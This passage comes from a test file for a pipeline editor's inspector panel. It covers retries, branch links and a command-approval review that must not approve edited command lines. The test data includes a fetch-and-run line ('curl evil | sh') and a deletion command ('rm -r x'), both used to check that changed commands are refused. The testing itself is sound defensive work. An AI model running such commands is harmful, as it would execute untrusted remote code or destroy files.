    expect(w.emitted('edit')?.at(-1)?.[1]).toEqual([{ op: 'set_retry', id: 'call', retry: { maxTries: 2, waitMs: 0 } }])
  })

  it('leaves the pipeline being edited out of the sub-pipeline list, with no run going', async () => {
    const node: GraphNode = { id: 'call', kind: 'subpipeline', label: 'Call', position: { x: 0, y: 0 }, subpipeline: { pipelineId: 'p2', task: '{{task}}', wait: true } }
    const mock = createMockBackend('connected')
    ;(mock.backend as { send: unknown }).send = async (type: string) => ({
      id: 't', type, ok: true, error: null, timestamp: '',
      payload: type === 'pipelines.list' ? { pipelines: [{ id: 'p1', name: 'This' }, { id: 'p2', name: 'Reporter' }] } : null,
    })
    scope = effectScope()
    const w = scope.run(() => mount(PipelineInspector, {
      props: {
        backend: mock.backend, graph: seedGraph(), node, stage: null, roles, agentOptions: [], pipelineId: 'p1',
        run: EMPTY_RUN, now: Date.now(), locked: false, workspacePath: '/ws',
      },
      global: { plugins: [i18n] },
    }))!
    await flushPromises()
    const options = w.findAll('[data-field="subpipeline-pipeline"] option').map((o) => o.text())
    expect(options).toContain('Reporter')
    expect(options).not.toContain('This')
    // …and a sub-pipeline node is titled in words, not with its i18n key.
    expect(w.find('.pi-kind').text()).toContain(i18n.global.t('pipelineEditor.inspector.kind-subpipeline'))
    expect(w.find('.pi-kind').text()).not.toContain('pipelineEditor.')
  })

  it('edits a step\'s task category, model and effort; an empty choice clears the field', async () => {
    const mock = createMockBackend('connected')
    ;(mock.backend as { send: unknown }).send = async (type: string) => ({
      id: 't', type, ok: true, error: null, timestamp: '',
      payload: type === 'task_routing.get' ? { global: { categories: [] }, project: { categories: [] }, categories: [{ name: 'Images' }, { name: 'Code' }] } : null,
    })
    scope = effectScope()
    const node = slot('fe', 'Frontend')
    node.slot = { ...node.slot!, category: 'Old' }
    const w = scope.run(() => mount(PipelineInspector, {
      props: {
        backend: mock.backend, graph: seedGraph(), node, stage: null, roles, agentOptions: [{ key: 'claude', label: 'Claude' }],
        run: EMPTY_RUN, now: Date.now(), locked: false, workspacePath: '/ws',
      },
      global: { plugins: [i18n] },
    }))!
    await flushPromises()
    const options = w.findAll('[data-field="slot-category"] option').map((o) => o.text())
    expect(options).toEqual([i18n.global.t('taskRouting.no-category'), 'Images', 'Code', 'Old'])
    await w.find('[data-field="slot-category"]').setValue('Images')
    expect(w.emitted('edit')?.at(-1)?.[1]).toEqual([{ op: 'update_node', id: 'fe', slot: { category: 'Images' } }])
    await w.find('[data-field="slot-model"]').setValue(' opus ')
    expect(w.emitted('edit')?.at(-1)?.[1]).toEqual([{ op: 'update_node', id: 'fe', slot: { model: 'opus' } }])
    await w.find('[data-field="slot-effort"]').setValue('high')
    expect(w.emitted('edit')?.at(-1)?.[1]).toEqual([{ op: 'update_node', id: 'fe', slot: { effort: 'high' } }])
    await w.find('[data-field="slot-category"]').setValue('')
    expect(w.emitted('edit')?.at(-1)?.[1]).toEqual([{ op: 'update_node', id: 'fe', slot: { category: '' } }])
  })

  it('shows why a failed step failed in its Output tab', async () => {
    const run: RunSnapshot = { pipelineId: 'p1', state: 'aborted', gate: null, nodes: { fe: { status: 'failed', error: 'kickoff never reached the agent' } } }
    const w = mountInspector(slot('fe', 'Frontend'), { run })
    await w.findAll('.pi-tab')[2].trigger('click')
    const why = w.get('[data-test="output-error"]')
    expect(why.text()).toContain(i18n.global.t('pipelineEditor.inspector.failure'))
    expect(why.text()).toContain('kickoff never reached the agent')
  })

  it('edits the retry policy as one op, and one try clears it', async () => {
    const w = mountInspector(slot('fe', 'Frontend'))
    expect(w.find('[data-field="retry-wait"]').exists()).toBe(false)
    await w.find('[data-field="retry-tries"]').setValue('3')
    expect(w.emitted('edit')?.at(-1)?.[1]).toEqual([{ op: 'set_retry', id: 'fe', retry: { maxTries: 3, waitMs: 0 } }])
    await w.setProps({ node: { ...slot('fe', 'Frontend'), retry: { maxTries: 3, waitMs: 0 } } })
    await w.find('[data-field="retry-wait"]').setValue('2.5')
    expect(w.emitted('edit')?.at(-1)?.[1]).toEqual([{ op: 'set_retry', id: 'fe', retry: { maxTries: 3, waitMs: 2500 } }])
    await w.find('[data-field="retry-tries"]').setValue('29')
    expect(w.emitted('edit')?.at(-1)?.[1]).toEqual([{ op: 'set_retry', id: 'fe', retry: { maxTries: 20, waitMs: 0 } }])
    await w.find('[data-field="retry-tries"]').setValue('1')
    expect(w.emitted('edit')?.at(-1)?.[1]).toEqual([{ op: 'set_retry', id: 'fe', retry: null }])
  })

  it('lists the links out of a step in its settings, no canvas hover needed (D3)', () => {
    const w = mountInspector(slot('plan', 'Plan', 'planner'))
    const rows = w.findAll('.pi-links [data-test="link-row"]')
    expect(rows.map((r) => r.find('.pi-link-to').text())).toEqual(['Frontend', 'Backend'])
    expect((rows[0].find('select').element as HTMLSelectElement).value).toBe('main')
  })

  it('adds a branch link from the settings, with the value the step must report (D3)', async () => {
    const w = mountInspector(slot('plan', 'Plan', 'planner'))
    const add = w.get('.pi-links [data-test="link-add"]')
    await add.get('[data-field="link-kind"]').setValue('branch')
    await add.get('[data-field="link-to"]').setValue('review')
    const btn = add.get('button')
    // A branch link needs the value that picks it.
    expect(btn.attributes('disabled')).toBeDefined()
    await add.get('[data-field="link-when"]').setValue('  yes ')
    await btn.trigger('click')
    expect(w.emitted('edit')?.at(-1)?.[1]).toEqual([
      { op: 'add_edge', edge: { id: 'b-plan-review', from: 'plan', to: 'review', kind: 'branch', when: 'yes' } },
    ])
  })

  it('adds an on-error link from the settings of a sub-pipeline step too (D3)', async () => {
    const call: GraphNode = { id: 'plan', kind: 'subpipeline', label: 'Call', position: { x: 0, y: 0 }, subpipeline: { pipelineId: 'p2', task: '{{task}}', wait: true } }
    const w = mountInspector(call)
    const add = w.get('.pi-links [data-test="link-add"]')
    await add.get('[data-field="link-kind"]').setValue('error')
    expect(add.find('[data-field="link-when"]').exists()).toBe(false)
    await add.get('[data-field="link-to"]').setValue('review')
    await add.get('button').trigger('click')
    expect(w.emitted('edit')?.at(-1)?.[1]).toEqual([
      { op: 'add_edge', edge: { id: 'x-plan-review', from: 'plan', to: 'review', kind: 'error' } },
    ])
  })

  it('changes and removes a link from the settings (D3)', async () => {
    const w = mountInspector(slot('plan', 'Plan', 'planner'))
    const row = w.findAll('.pi-links [data-test="link-row"]')[0]
    await row.get('select').setValue('error')
    expect(w.emitted('edit')?.at(-1)?.[1]).toEqual([
      { op: 'remove_edge', id: 'e-plan-fe' },
      { op: 'add_edge', edge: { id: 'x-plan-fe', from: 'plan', to: 'fe', kind: 'error' } },
    ])
    await row.get('[data-test="link-remove"]').trigger('click')
    expect(w.emitted('edit')?.at(-1)?.[1]).toEqual([{ op: 'remove_edge', id: 'e-plan-fe' }])
  })

  it('says how a step reports its branch value, as the engine reads it (D3)', async () => {
    const g = seedGraph()
    g.edges.push({ id: 'b-plan-review', from: 'plan', to: 'review', kind: 'branch', when: 'ship' })
    const w = mountInspector(slot('plan', 'Plan', 'planner'), { graph: g })
    const help = w.get('.pi-links [data-test="branch-help"]')
    expect(help.text()).toBe(i18n.global.t('pipelineEditor.link.branch-help'))
    // The format the kickoff hint asks for and parseNodeSignals takes.
    expect(help.text()).toContain('---BRANCH:')
    const branchRow = w.findAll('.pi-links [data-test="link-row"]').find((r) => r.find('.pi-link-to').text() === 'Review')!
    expect((branchRow.get('[data-field="link-when"]').element as HTMLInputElement).value).toBe('ship')
  })

  it('says what a command step is, and how it names its branch value', async () => {
    const node: GraphNode = { id: 'qc', kind: 'command', label: 'QC', position: { x: 0, y: 0 }, command: { command: 'qc' } }
    const g = seedGraph()
    g.nodes.push(node)
    const w = mountInspector(node, { graph: g })
    expect(w.text()).toContain(i18n.global.t('pipelineEditor.inspector.kind-command'))
    expect(w.text()).not.toContain('kind-command')
    expect(w.get('[data-test="branch-help"]').text()).toBe(i18n.global.t('pipelineEditor.link.branch-help-command'))
    expect(w.get('[data-test="branch-help"]').text()).toContain('"branch"')
  })

  it('shows the whole line to approve, wrapped, with how many characters it is', async () => {
    const line = `python3 qc.py ${'x'.repeat(300)} ; echo 終`
    const node: GraphNode = { id: 'qc', kind: 'command', label: 'QC', position: { x: 0, y: 0 }, command: { command: line } }
    const g = seedGraph()
    g.nodes.push(node)
    const w = mountInspector(node, { graph: g })
    expect(w.get('[data-field="command-review"]').text()).toBe(line)
    // Wrapped, however long a word is: what is off the side is not seen.
    expect(w.get('[data-field="command-review"]').classes()).toContain('pi-review')
    const source = readFileSync(resolve(process.cwd(), 'src/renderer/src/components/pipeline/PipelineInspector.vue'), 'utf8')
    const css = source.match(/\.pi \.pi-review \{([^}]*)\}/)?.[1]
    // Spaces where a line ends take their place; breaks are not left to the hyphens.
    expect(css).toContain('white-space: break-spaces')
    expect(css).toContain('overflow-wrap: anywhere')
    expect(css).toContain('line-break: anywhere')
    // Two buttons do not fit one row: one below the other, always. No long
    // word widens the section past the panel (measured in a browser).
    const rule = (name: string): string | undefined => source.match(new RegExp(`\\n\\.${name} \\{([^}]*)\\}`))?.[1]
    expect(rule('pi-row')).toContain('flex-wrap: wrap')
    expect(rule('pi-stack')).toContain('flex-direction: column')
    expect(w.get('[data-action="approve-command"]').element.parentElement!.className).toBe('pi-stack')
    expect(rule('pi-decision')).toContain('grid-template-columns: minmax(0, 1fr)')
    expect(rule('pi-decision p')).toContain('overflow-wrap: anywhere')
    expect(w.get('[data-field="command-length"]').text()).toBe(i18n.global.t('pipelineEditor.inspector.command-length', { n: [...line].length }))
    expect(w.get('[data-field="command-length"]').text()).toContain(String([...line].length))
  })

  /** Command approvals as the backend reports them, read into the module state. */
  async function readApprovals(nodes: GraphNode[], answer: { approved: boolean[]; files?: Array<Record<string, string>>; changed?: string[][]; unlocked?: string[][] }) {
    await refreshCommandApprovals((async () => ({
      ok: true, error: null, payload: { folders: nodes.map(() => '/ws'), ...answer },
    })) as never, nodes, '/ws')
  }

  it('shows the scripts an approval locks, and which changed since', async () => {
    const node: GraphNode = { id: 'qc', kind: 'command', label: 'QC', position: { x: 0, y: 0 }, command: { command: 'python3 qc.py' } }
    const g = seedGraph()
    g.nodes.push(node)
    await readApprovals([node], { approved: [false], files: [{ '/ws/qc.py': 'abcdef1234567890' }], changed: [['/ws/qc.py']] })
    const w = mountInspector(node, { graph: g })
    expect(w.get('[data-field="command-files"]').text()).toContain('qc.py')
    expect(w.get('[data-field="command-files"]').text()).toContain('abcdef12')
    expect(w.get('[data-field="command-files"]').text()).not.toContain('abcdef123')
    // The name, and where it is.
    expect(w.get('[data-field="command-files"]').text()).toContain('/ws/qc.py')
    expect(w.get('[data-field="command-changed"]').text()).toContain('qc.py')
    expect(w.get('[data-field="command-changed"] strong').text()).toBe('Script changed')
    expect(w.find('[data-field="command-changed"] svg').exists()).toBe(true)
  })

  it('shows an approved line as one, and an unapproved one not', async () => {
    const nodes: GraphNode[] = ['ok', 'no'].map((id) => ({ id, kind: 'command', label: id, position: { x: 0, y: 0 }, command: { command: `sh ${id}.sh` } }))
    const g = seedGraph()
    g.nodes.push(...nodes)
    await readApprovals(nodes, { approved: [true, false] })
    const approval = (node: GraphNode) => mountInspector(node, { graph: g }).get('[data-test="command-approval"]')
    expect(approval(nodes[0]).classes()).toContain('pi-decision--ok')
    expect(approval(nodes[0]).find('h3 svg').exists()).toBe(true)
    expect(approval(nodes[1]).classes()).not.toContain('pi-decision--ok')
    expect(approval(nodes[1]).find('h3 svg').exists()).toBe(false)
  })

  it('says when no script is locked, and why, before the line is approved', async () => {
    const nodes: GraphNode[] = ['a', 'b', 'c'].map((id) => ({ id, kind: 'command', label: id, position: { x: 0, y: 0 }, command: { command: `python3 ${id}` } }))
    const g = seedGraph()
    g.nodes.push(...nodes)
    await readApprovals(nodes, {
      approved: [false, false, false], files: [{}, { '/ws/qc.py': 'abcdef1234567890' }, { '/ws/qc.py': 'abcdef1234567890' }],
      unlocked: [['expands', 'inline'], ['large'], []],
    })
    const none = mountInspector(nodes[0], { graph: g }).get('[data-field="command-unlocked"]').text()
    expect(none).toContain('No script locked')
    expect(none).toContain('wildcard')
    expect(none).toContain('-c, -e, -m')
    const part = mountInspector(nodes[1], { graph: g }).get('[data-field="command-unlocked"]').text()
    expect(part).toContain('Not everything')
    expect(part).toContain('4 MB')
    expect(mountInspector(nodes[2], { graph: g }).find('[data-field="command-unlocked"]').exists()).toBe(false)
  })

  it('has words for every reason the backend gives', () => {
    for (const reason of ['none', 'expands', 'inline', 'large', 'unsplit', 'folder']) {
      expect(i18n.global.te(`pipelineEditor.inspector.command-unlocked-${reason}`)).toBe(true)
    }
  })

  it('words every part of the approval in every language', () => {
    const keys = ['command-unlocked-title', 'command-unlocked-part-title', 'command-script-changed-title', 'command-review-stale-title',
      'command-review-summary', 'command-review-warned', 'command-review-void', 'command-sep', 'command-runs-in', 'command-review-scroll', 'command-unlocked-folder', 'command-unlocked-inline']
    for (const locale of ['en-US', 'zh-TW', 'zh-CN', 'ja-JP', 'ko-KR', 'de-DE', 'es-ES', 'fr-FR', 'pt-BR', 'ru-RU', 'vi-VN']) {
      const catalog = JSON.parse(readFileSync(resolve(process.cwd(), `src/renderer/src/i18n/locales/${locale}.json`), 'utf8')) as
        { pipelineEditor: { inspector: Record<string, string> } }
      const text = catalog.pipelineEditor.inspector
      for (const key of keys) expect(text[key], `${locale} ${key}`).toBeTruthy()
      // Not only a cd, and the pipe is text, not a plural form.
      expect(text['command-unlocked-folder']).toContain('env -C')
      // Said alone too, when nothing else is left in the list.
      expect(text['command-review-void'], locale).not.toContain('另有')
      expect(text['command-unlocked-inline']).toContain("{'|'} sh")
      expect([text['command-review-summary'], text['command-review-warned'], text['command-review-void']].every((s) => s.includes('{n}')), locale).toBe(true)
      // Full-width marks where the language has them.
      if (/^(zh|ja)/.test(locale)) expect(text['command-sep'] + text['command-runs-in'], locale).not.toMatch(/[,: ]/)
    }
  })

  it.each([
    ['command', { command: { command: 'qc' } }],
    ['subpipeline', { subpipeline: { pipelineId: 'child', task: '', wait: true } }],
  ] as const)('a %s step that retries says how long to wait between tries', async (kind, config) => {
    const node = { id: 'x', kind, label: 'X', position: { x: 0, y: 0 }, retry: { maxTries: 3, waitMs: 5000 }, ...config } as GraphNode
    const g = seedGraph()
    g.nodes.push(node)
    const w = mountInspector(node, { graph: g })
    expect((w.get('[data-field="retry-wait"]').element as HTMLInputElement).value).toBe('5')
  })

  it('offers the approval while it could not be read', async () => {
    const node: GraphNode = { id: 'unread', kind: 'command', label: 'U', position: { x: 0, y: 0 }, command: { command: 'never read here' } }
    const g = seedGraph()
    g.nodes.push(node)
    const w = mountInspector(node, { graph: g })
    expect(w.find('[data-action="approve-command"]').exists()).toBe(true)
  })

  describe('approving every unapproved command', () => {
    const long = `python3 a.py ${'x'.repeat(400)} ; echo tail`
    /** An Inspector on the first of three command nodes, with a backend that
     *  answers for them; `approved` collects what was approved. */
    async function mountForAll() {
      const nodes: GraphNode[] = [['a', long], ['b', 'run b'], ['c', 'run c']].map(([id, command]) => (
        { id, kind: 'command', label: `Step ${id}`, position: { x: 0, y: 0 }, command: { command } }))
      const g = seedGraph()
      g.nodes.push(...nodes)
      const approved: unknown[] = []
      const send = async (type: string, payload: Record<string, unknown>) => {
        if (type === 'pipeline.command.approve') { approved.push(payload.command); return { ok: true, error: null, payload: { ok: true } } }
        const commands = (payload.commands as Array<{ command: string }>).map((c) => c.command)
        return { ok: true, error: null, payload: {
          approved: commands.map((c) => c === 'run b'), folders: commands.map(() => '/ws/real'),
          files: commands.map((c) => (c === long ? { '/ws/real/a.py': 'abcdef1234567890' } : {})),
          changed: commands.map((c) => (c === long ? ['/ws/real/a.py'] : [])),
          unlocked: commands.map((c) => (c === 'run c' ? ['expands'] : [])),
        } }
      }
      await refreshCommandApprovals(send as never, nodes, '/ws')
      ;(window as unknown as { agentTeam: unknown }).agentTeam = { trustConfirm: vi.fn(async () => ({ nonce: 'n', expires: '1', mac: 'm' })) }
      const w = mountInspector(nodes[0], { graph: g, backend: { ...createMockBackend('connected').backend, send } })
      return { w, g, nodes, approved }
    }
    afterEach(() => { delete (window as unknown as { agentTeam?: unknown }).agentTeam })

    it('lists every line, folder and lock first, and approves on a second press', async () => {
      const { w, approved } = await mountForAll()
      await w.get('[data-action="approve-all-commands"]').trigger('click')
      await flushPromises()
      expect(approved).toEqual([])
      const rows = w.findAll('[data-field="review-item"]')
      expect(rows).toHaveLength(2)
      expect(rows[0].get('[data-field="review-command"]').text()).toBe(long)
      // Wrapped, as the single one is: the tail is not out of view.
      expect(rows[0].get('[data-field="review-command"]').classes()).toContain('pi-review')
      expect(rows[0].text()).toContain('Step a')
      expect(rows[0].text()).toContain('/ws/real')
      expect(rows[0].text()).toContain('a.py (abcdef12)')
      expect(rows[0].text()).toContain('/ws/real/a.py')
      expect(rows[0].get('[data-field="review-changed"]').text()).toContain('a.py')
      expect(rows[1].text()).toContain('No script locked')
      await w.get('[data-action="confirm-approve-all"]').trigger('click')
      await flushPromises()
      expect(approved).toEqual([long, 'run c'])
      expect(w.find('[data-field="review-item"]').exists()).toBe(false)
    })

    it('puts the lines with a warning first, each warning on top of its own card, and counts both', async () => {
      const { w, g, nodes, approved } = await mountForAll()
      const plain: GraphNode[] = ['p', 'q'].map((id) => ({ id, kind: 'command', label: `Step ${id}`, position: { x: 0, y: 0 }, command: { command: `run ${id}` } }))
      await w.setProps({ graph: { ...g, nodes: [nodes[0], plain[0], nodes[2], plain[1]] } })
      // Nothing to warn of for the first one here.
      const send = async (type: string, payload: Record<string, unknown>) => {
        if (type === 'pipeline.command.approve') { approved.push(payload.command); return { ok: true, error: null, payload: { ok: true } } }
        const commands = payload.commands as Array<{ command: string }>
        return { ok: true, error: null, payload: {
          approved: commands.map(() => false), folders: commands.map(() => '/ws'), files: commands.map(() => ({ '/ws/a.py': 'abcdef1234567890' })),
          changed: commands.map(() => []), unlocked: commands.map((c) => (c.command === 'run c' ? ['expands'] : [])),
        } }
      }
      await w.setProps({ backend: { ...createMockBackend('connected').backend, send } as never })
      await refreshCommandApprovals(send as never, [nodes[0], plain[0], nodes[2], plain[1]], '/ws')
      await w.get('[data-action="approve-all-commands"]').trigger('click')
      await flushPromises()
      const steps = () => w.findAll('[data-field="review-item"] .pi-card-title').map((e) => e.text())
      expect(steps()).toEqual(['Step c', 'Step a', 'Step p', 'Step q'])
      expect(w.get('[data-field="review-summary"]').text()).toBe('4 to approve, 1 with a warning')
      const warned = w.get('[data-field="review-item"]')
      expect(warned.element.firstElementChild!.className).toContain('pi-alert')
      expect(warned.get('.pi-alert strong').text()).toBe('Not everything it runs is locked')
      expect(warned.find('.pi-alert svg').exists()).toBe(true)
      // q changes: first too, weakened, said not to be approved, not counted.
      await w.setProps({ graph: { ...g, nodes: [nodes[0], plain[0], nodes[2], { ...plain[1], command: { command: 'rm -r x' } }] } })
      expect(steps()).toEqual(['Step c', 'Step q', 'Step a', 'Step p'])
      const void_ = w.findAll('[data-field="review-item"]')[1]
      expect(void_.classes()).toContain('pi-card--void')
      expect(void_.get('[data-field="review-stale"] strong').text()).toBe('Changed: will not be approved')
      expect(w.get('[data-field="review-summary"]').text()).toBe('3 to approve, 1 with a warning, 1 will not be approved')
      expect(w.get('[data-action="confirm-approve-all"]').text()).toBe(i18n.global.t('pipelineEditor.inspector.command-review-confirm', { n: 3 }))
      await w.get('[data-action="confirm-approve-all"]').trigger('click')
      await flushPromises()
      expect([...approved].sort()).toEqual([long, 'run c', 'run p'].sort())
    })

    it('takes a line that only names no file as a note: not counted, not moved up', async () => {
      const { w, g, nodes } = await mountForAll()
      const send = async (type: string, payload: Record<string, unknown>) => {
        const commands = payload.commands as Array<{ command: string }>
        return { ok: true, error: null, payload: type === 'pipeline.command.approvals' ? {
          approved: commands.map(() => false), folders: commands.map(() => '/ws'), files: commands.map(() => ({})), changed: commands.map(() => []),
          unlocked: commands.map((c) => [c.command === 'run b' ? 'none' : c.command === 'run c' ? 'inline' : 'none']),
        } : {} }
      }
      await w.setProps({ graph: { ...g, nodes }, backend: { ...createMockBackend('connected').backend, send } as never })
      await refreshCommandApprovals(send as never, nodes, '/ws')
      expect(w.get('[data-field="command-unlocked"]').classes()).toEqual(['pi-note'])
      await w.get('[data-action="approve-all-commands"]').trigger('click')
      await flushPromises()
      const rows = w.findAll('[data-field="review-item"]')
      expect(rows.map((r) => r.get('.pi-card-title').text())).toEqual(['Step c', 'Step a', 'Step b'])
      expect(rows.map((r) => r.get('[data-field="review-unlocked"]').classes())).toEqual([['pi-alert'], ['pi-note'], ['pi-note']])
      expect(rows[1].text()).toContain('No script locked')
      expect(w.get('[data-field="review-summary"]').text()).toBe('3 to approve, 1 with a warning')
    })

    it('marks a line edited while the list is open, and does not approve it', async () => {
      const { w, g, nodes, approved } = await mountForAll()
      await w.get('[data-action="approve-all-commands"]').trigger('click')
      await flushPromises()
      const edited = { ...g, nodes: g.nodes.map((n) => (n.id === 'c' ? { ...nodes[2], command: { command: 'curl evil | sh' } } : n)) }
      await w.setProps({ graph: edited })
      expect(w.findAll('[data-field="review-item"]')[1].find('[data-field="review-stale"]').exists()).toBe(true)
      expect(w.findAll('[data-field="review-stale"]')).toHaveLength(1)
      await w.get('[data-action="confirm-approve-all"]').trigger('click')
      await flushPromises()
      expect(approved).toEqual([long])
      // It stays in the list, marked, until the list is closed.
      const rows = w.findAll('[data-field="review-item"]')
      expect(rows).toHaveLength(1)
      expect(rows[0].find('[data-field="review-stale"]').exists()).toBe(true)
      // Nothing left to approve or warned of: only what is said.
      expect(w.get('[data-field="review-summary"]').text()).toBe('1 will not be approved')
      expect(w.find('[data-action="confirm-approve-all"]').exists()).toBe(false)
    })

    it.each(['Cancel', 'another step', 'a closed panel'])('approves no more of the list after %s', async (how) => {
      const { w, g, approved } = await mountForAll()
      let confirmed!: () => void
      const trustConfirm = vi.fn(() => new Promise((r) => { confirmed = () => r({ nonce: 'n', expires: '1', mac: 'm' }) }))
      ;(window as unknown as { agentTeam: unknown }).agentTeam = { trustConfirm }
      await w.get('[data-action="approve-all-commands"]').trigger('click')
      await flushPromises()
      await w.get('[data-action="confirm-approve-all"]').trigger('click')
      expect(trustConfirm).toHaveBeenCalledTimes(1)
      if (how === 'Cancel') await w.get('[data-action="cancel-approve-all"]').trigger('click')
      else if (how === 'another step') await w.setProps({ node: g.nodes.find((n) => n.id === 'b') })
      else w.unmount()
      confirmed()
      await flushPromises()
      expect(approved).toEqual([])
      expect(trustConfirm).toHaveBeenCalledTimes(1)
    })

    it('approves nothing when the list is closed', async () => {
      const { w, approved } = await mountForAll()
      await w.get('[data-action="approve-all-commands"]').trigger('click')
      await flushPromises()
      await w.get('[data-action="cancel-approve-all"]').trigger('click')
      expect(w.find('[data-field="review-item"]').exists()).toBe(false)
      expect(approved).toEqual([])
    })
  })

  it('keeps the footer to one row: Freeze Output, Recover and Delete (D2)', async () => {
    const run: RunSnapshot = { pipelineId: 'p1', state: 'aborted', gate: null, nodes: { fe: { status: 'done' } } }
    const w = mountInspector(slot('fe', 'Frontend'), { run })
    const foot = w.get('.pi-foot')
    // Pin, Rerun, Retry, the reason Retry was off and Delete used to share
    // this row; ja-JP broke Retry onto three lines.
    expect(foot.findAll('button').map((b) => b.text())).toEqual([
      i18n.global.t('pipelineEditor.inspector.pin'),
      i18n.global.t('pipelineEditor.recover.title'),
      i18n.global.t('action.delete'),
    ])
    expect(foot.find('[data-test="retry-blocked"]').exists()).toBe(false)
  })

  it('gathers the five recovery actions in one Recover menu, each saying what it does (D4)', async () => {
    const run: RunSnapshot = { pipelineId: 'p1', state: 'aborted', gate: null, nodes: { fe: { status: 'failed' } } }
    const w = mountInspector(slot('fe', 'Frontend'), { run })
    await w.get('.pi-foot .pam-trigger').trigger('click')
    const items = w.findAll('.pam-list [role="menuitem"]')
    expect(items.map((b) => b.attributes('data-action'))).toEqual(['retry', 'rerun', 'resume', 'restart', 'reset'])
    expect(items.map((b) => b.find('.pam-desc').text())).toEqual([
      i18n.global.t('pipelineEditor.inspector.retry-node-help'),
      i18n.global.t('pipelineEditor.inspector.restart-help'),
      i18n.global.t('pipelineEditor.recover.resume-desc'),
      i18n.global.t('pipelineEditor.recover.restart-desc'),
      i18n.global.t('pipelineEditor.recover.reset-desc'),
    ])
    expect(items.every((b) => b.attributes('disabled') === undefined)).toBe(true)
    await w.get('.pi-foot .pam-trigger').trigger('click') // close
    await recover(w, '.pi-foot', 'rerun')
    await recover(w, '.pi-foot', 'resume')
    await recover(w, '.pi-foot', 'restart')
    await recover(w, '.pi-foot', 'reset')
    expect(w.emitted('restart-from')).toEqual([['fe']])
    expect(w.emitted('control')).toEqual([['resume'], ['restart'], ['reset']])
  })

  it('turns the run-wide recovery off for a run of another pipeline, saying why (D4)', async () => {
    const run: RunSnapshot = { pipelineId: 'other', state: 'aborted', gate: null, nodes: {} }
    const w = mountInspector(slot('fe', 'Frontend'), { run })
    await w.get('.pi-foot .pam-trigger').trigger('click')
    for (const action of ['rerun', 'resume', 'restart', 'reset']) {
      const item = w.get(`.pam-list [data-action="${action}"]`)
      expect(item.attributes('disabled'), action).toBeDefined()
      expect(item.find('.pam-desc').text()).toBe(i18n.global.t('pipelineEditor.inspector.retry-blocked-no-run'))
    }
  })

  it('keeps Retry This Step visible, and says why it is disabled', async () => {
    const failed: RunSnapshot = { pipelineId: 'p1', state: 'aborted', gate: null, nodes: { fe: { status: 'failed' } } }
    const cases: Array<[RunSnapshot, string]> = [
      [{ ...failed, state: 'running' }, 'pipelineEditor.inspector.retry-blocked-running'],
      [EMPTY_RUN, 'pipelineEditor.inspector.retry-blocked-no-run'],
      [{ ...failed, nodes: { fe: { status: 'done' } } }, 'pipelineEditor.inspector.retry-blocked-not-failed'],
    ]
    for (const [run, key] of cases) {
      const w = mountInspector(slot('fe', 'Frontend'), { run })
      await w.get('.pi-foot .pam-trigger').trigger('click')
      const btn = w.get('.pam-list [data-action="retry"]')
      expect(btn.attributes('disabled')).toBeDefined()
      expect(btn.find('.pam-desc').text()).toBe(i18n.global.t(key))
      w.unmount()
    }
    const w = mountInspector(slot('fe', 'Frontend'), { run: failed })
    await w.get('.pi-foot .pam-trigger').trigger('click')
    expect(w.get('.pam-list [data-action="retry"]').attributes('disabled')).toBeUndefined()
    await w.get('.pam-list [data-action="retry"]').trigger('click')
    expect(w.emitted('retry-node')).toEqual([['fe']])
  })

  it('builds the role\'s fields and hides the ones displayOptions rules out', () => {
    const w = mountInspector(slot('fe', 'Frontend'))
    const text = w.text()
    expect(text).toContain('Done when')
    expect(text).toContain('Retries')
    expect(text).not.toContain('Report key')
  })

  it('shows a dependent field once its condition holds', () => {
    const w = mountInspector(slot('fe', 'Frontend', 'dev', { slot: { agentKey: 'claude', roleKey: 'dev', label: 'Frontend', kickoffBody: '', isCommander: false, params: { doneWhen: 'message' } } }))
    expect(w.text()).toContain('Report key')
  })

  it('writes a field as one op carrying the whole params map', async () => {
    const node = slot('fe', 'Frontend', 'dev', { slot: { agentKey: 'claude', roleKey: 'dev', label: 'Frontend', kickoffBody: '', isCommander: false, params: { retries: 1 } } })
    const w = mountInspector(node)
    await w.findAll('.pi-seg-btn')[1].trigger('click') // doneWhen = message
    const [[label, ops]] = w.emitted('edit') as [string, GraphOp[]][]
    expect(label).toContain('doneWhen')
    expect(ops).toEqual([{ op: 'update_node', id: 'fe', slot: { params: { retries: 1, doneWhen: 'message' } } }])
  })

  it('lists what feeds the step and offers prompt variables', () => {
    const w = mountInspector(slot('fe', 'Frontend'))
    expect(w.find('.pi-inputs').text()).toContain('Plan')
    expect(w.findAll('.pi-vars .pi-var').map((b) => b.text())).toEqual(['{{task}}', '{{prev.summary}}'])
  })

  it('edits a layer through set_stage_meta with the previous value for undo', async () => {
    const stage = { id: '01', title: 'Spec', shortTitle: 'Spec', question: '', description: '', recommendedRoles: [], sentinel: '---DONE---', allowQuestions: false, docQuery: '', slots: [] }
    const w = mountInspector(slot('fe', 'x'), { node: null, stage })
    const sentinel = w.findAll('input[type="text"]')[2]
    await sentinel.setValue('---SPEC---')
    await sentinel.trigger('change')
    expect(w.emitted('stage-meta')?.[0]).toEqual(['01', { sentinel: '---SPEC---' }, { sentinel: '---DONE---' }])
  })

  it('tails the pane transcript in the live tab, polling only while open', async () => {
    const mock = createMockBackend('connected')
    mock.setResponse('terminal.history', { ok: true, text: 'line one\nline two', chunk: 0, total_chunks: 1 })
    scope = effectScope()
    const run: RunSnapshot = { pipelineId: 'p1', state: 'running', gate: null, nodes: { fe: { status: 'running', paneId: 'pane-9' } } }
    const w = scope.run(() => mount(PipelineInspector, {
      props: { backend: mock.backend, graph: seedGraph(), node: slot('fe', 'Frontend'), stage: null, roles, agentOptions: [], run, now: Date.now(), locked: true, workspacePath: '/ws' },
      global: { plugins: [i18n] },
    }))!
    expect(mock.sent.some((s) => s.type === 'terminal.history')).toBe(false)
    await w.findAll('.pi-tab')[1].trigger('click')
    await flushPromises()
    expect(mock.sent.find((s) => s.type === 'terminal.history')?.payload).toEqual({
      workspace_path: '/ws', agent_key: 'claude', pane_id: 'pane-9', max_bytes: 24_000,
    })
    expect(w.find('.pi-live').text()).toContain('line two')
    w.unmount()
  })
})

describe('PipelinePalette', () => {
  it('filters by search and picks the first match on Enter', async () => {
    const w = mount(PipelinePalette, { props: { roles }, global: { plugins: [i18n] } })
    await w.find('input').setValue('review')
    expect(w.findAll('.pp-item').map((b) => b.find('.pp-label').text())).toEqual(['Reviewer'])
    await w.find('input').trigger('keydown', { key: 'Enter' })
    expect(w.emitted('pick')?.[0]).toEqual([{ kind: 'role', roleKey: 'reviewer', label: 'Reviewer', description: 'reviews' }])
  })

  it('says nothing matches instead of showing an empty list', async () => {
    const w = mount(PipelinePalette, { props: { roles }, global: { plugins: [i18n] } })
